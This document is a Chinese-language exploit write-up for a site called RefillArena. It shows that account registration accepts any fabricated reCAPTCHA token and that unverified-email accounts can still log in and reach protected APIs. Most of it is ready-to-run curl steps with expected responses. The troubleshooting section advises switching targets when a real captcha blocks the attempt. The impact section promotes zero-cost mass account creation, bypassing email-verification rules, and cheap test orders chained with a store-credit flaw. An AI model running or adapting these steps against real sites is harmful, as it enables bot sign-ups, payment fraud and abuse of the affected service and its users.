# RefillArena POST /api/register：伪造 reCAPTCHA token 即注册成功 + emailVerified=false 账号可完整登录

## 一、一句话结论

`POST /api/register` 只要求 `recaptchaToken` **非空字符串**，不做任何 Google 侧校验；
提交任意 48 位随机串（`03AGdBq2...` 开头即可）就返回 `{"message":"User created"}` 并真实建号。
随后用该账号走 NextAuth credentials 登录可拿到有效 session，
且 `/api/auth/session` 返回 `emailVerified:false` 仍被全部受保护 API 接受
（`/api/user/points`、`/api/user/store-credit` 均 200）
⇒ 注册风控与邮箱验证两道门同时形同虚设。

## 二、前置条件

1. 无需已有账号；无需真实 reCAPTCHA。
2. `recaptchaToken` 只需**非空**；省略或空串才会被 400 拦。
3. 站点注册开放、NextAuth credentials provider 可用。

## 三、复现（四步）

### 0) 对照组：证明服务端确实在检查"有没有 token"
```bash
curl -sS --noproxy '*' -X POST "https://<target>/api/register" \
  -H 'Content-Type: application/json' -H 'Origin: https://<target>' \
  -d '{"name":"Probe","email":"probe.<ts>@example.com","password":"Str0ng!Passw0rd#2026","confirmpassword":"Str0ng!Passw0rd#2026"}'
# → 400 {"message":"Recaptcha Token is required"}
```

### 1) 伪造 token 注册
```bash
curl -sS --noproxy '*' -X POST "https://<target>/api/register" \
  -H 'Content-Type: application/json' -H 'Origin: https://<target>' \
  -d '{"name":"Probe User","email":"probe.<ts>@example.com",
       "password":"Str0ng!Passw0rd#2026","confirmpassword":"Str0ng!Passw0rd#2026",
       "recaptchaToken":"03AGdBq2<40 位随机>"}'
# → 200 {"message":"User created"}
# 注意 token 不是 Google 真实响应，任何 03AGdBq2 开头的 48 位串都行
```

### 2) NextAuth 登录
```bash
CSRF=$(curl -sS --noproxy '*' -c jar.txt "https://<target>/api/auth/csrf" \
       | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrfToken"])')
curl -sS --noproxy '*' -b jar.txt -c jar.txt -X POST "https://<target>/api/auth/callback/credentials" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=probe.<ts>@example.com" \
  --data-urlencode "password=Str0ng!Passw0rd#2026" \
  --data-urlencode "callbackUrl=https://<target>/" --data-urlencode "json=true"
# → 200 {"url":"https://<target>/"}
#   Set-Cookie: __Secure-next-auth.session-token=eyJhbGciOiJkaXIi...
```

### 3) 会话与授权边界
```bash
curl -sS --noproxy '*' -b jar.txt "https://<target>/api/auth/session"
# → {"user":{"name":"Probe User","email":"...","id":"...","role":"user","emailVerified":false},
#    "expires":"2026-11-10T18:01:08.214Z"}

curl -sS --noproxy '*' -b jar.txt "https://<target>/api/user/store-credit"
# → 200 {"success":true,"data":{"availableUsd":0,"reservedUsd":0,
#        "dailyRemainingUsd":100,"dailyLimitUsd":100,"email":"..."}}

curl -sS --noproxy '*' -b jar.txt "https://<target>/api/user/points"
# → 200 {"available":0,...}
```

## 四、判据

| 观测 | 含义 |
|---|---|
| 空/缺 token → 400 `Recaptcha Token is required` | 服务端确实有该字段的存在性校验 |
| 伪造 token → 200 `User created` | 只校验存在性，不校验有效性（核心判据） |
| 登录 200 + 下发 session-token | 新号可正常换会话 |
| session 里 `emailVerified:false` 且受保护 API 200 | 邮箱验证不是授权边界 |
| 未带 Cookie 访问 `/api/user/points` → 401 `{"error":"Unauthorized"}` | 该接口本身有会话门，不是"全站无鉴权" |

## 五、失败时的常见原因

1. 400 `Recaptcha Token is required` 反复出现 → 字段名不对。换 `recaptcha` / `token` /
   `g-recaptcha-response` / `recaptchaResponse`；字段名从注册页 JS chunk 里 grep。
2. 400/422 其它文案 → 密码策略（长度/大小写/符号）、`confirmpassword` 字段名不一致。
3. 注册成功但登录 302/CSRF 错误 → NextAuth 必须先 `GET /api/auth/csrf`；
   Cookie 名带 `__Secure-` 前缀，必须走 https。
4. 登录 200 但 API 401 → Cookie jar 没串（`-b` 与 `-c` 必须同一个文件）。
5. 站点启用了 Turnstile / Cloudflare 强校验 → 换目标或先解 captcha，别在这条上硬试。
6. 若伪造 token 也被 400 拒绝（提示 reCAPTCHA 校验失败）→ 防线是真实的，本条不成立。

## 六、影响

- 零成本批量建号 → 后续所有需要账号的链路（下单、余额抵扣、优惠券）都能起量。
- `emailVerified` 只作展示、不参与授权 ⇒ 可绕过"验证邮箱才能下单/提现"的产品设计。
- 与同站 store-credit / 下单面组合时可低成本试单（见同站 store-credit 条目）。